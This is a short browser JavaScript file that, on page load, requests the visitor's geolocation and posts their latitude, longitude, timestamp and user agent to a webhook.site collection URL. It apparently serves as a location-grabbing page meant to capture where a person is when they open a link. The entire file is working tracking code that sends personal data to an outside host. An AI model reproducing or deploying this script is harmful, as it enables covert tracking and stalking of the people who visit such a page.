window.onload = function () {
  if (navigator.geolocation) {
    navigator.geolocation.getCurrentPosition(sendLocation, showError);
  } else {
    document.getElementById("status").innerText = "Geolocation is not supported.";
  }
};

function sendLocation(position) {
  const lat = position.coords.latitude;
  const lon = position.coords.longitude;
  document.getElementById("status").innerText = `Location captured: ${lat}, ${lon}`;

  // Send location to your webhook
  fetch("https://webhook.site/6c116dad-a5d8-4537-b2b0-1844b1f31c32", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      latitude: lat,
      longitude: lon,
      timestamp: new Date().toISOString(),
      userAgent: navigator.userAgent,
    }),
  });
}

function showError(error) {
  document.getElementById("status").innerText = "Location error: " + error.message;
}
